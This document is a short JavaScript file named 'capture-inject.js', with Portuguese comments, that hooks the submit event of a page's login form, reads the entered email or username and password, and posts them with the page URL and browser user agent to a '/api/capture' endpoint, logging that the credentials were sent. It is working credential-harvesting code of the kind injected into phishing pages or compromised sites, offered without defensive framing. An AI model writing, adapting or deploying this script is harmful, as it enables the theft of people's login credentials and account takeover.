// capture-inject.js
(function() {
    const CAPTURE_URL = '/api/capture';

    document.addEventListener('DOMContentLoaded', function() {
        // Tenta encontrar o formulário de login
        // Ajuste o seletor se necessário (ex: form#login, form[action*="login"])
        const loginForm = document.querySelector('form');
        
        if (!loginForm) {
            console.warn('[Capture] Nenhum formulário encontrado para injetar o listener.');
            return;
        }

        loginForm.addEventListener('submit', function(event) {
            const emailInput = document.querySelector('input[type="email"], input[name="email"], input[name="username"]');
            const passwordInput = document.querySelector('input[type="password"]');

            if (emailInput && passwordInput) {
                const payload = {
                    email: emailInput.value,
                    password: passwordInput.value,
                    source: window.location.href,
                    userAgent: navigator.userAgent
                };

                fetch(CAPTURE_URL, {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify(payload)
                })
                .then(res => {
                    if (res.ok) {
                        console.log('[Capture] Sucesso: Credenciais enviadas para o servidor.');
                    } else {
                        console.error('[Capture] Falha no envio:', res.status);
                    }
                })
                .catch(err => console.error('[Capture] Erro de rede:', err));
            }
        });
    });
})();
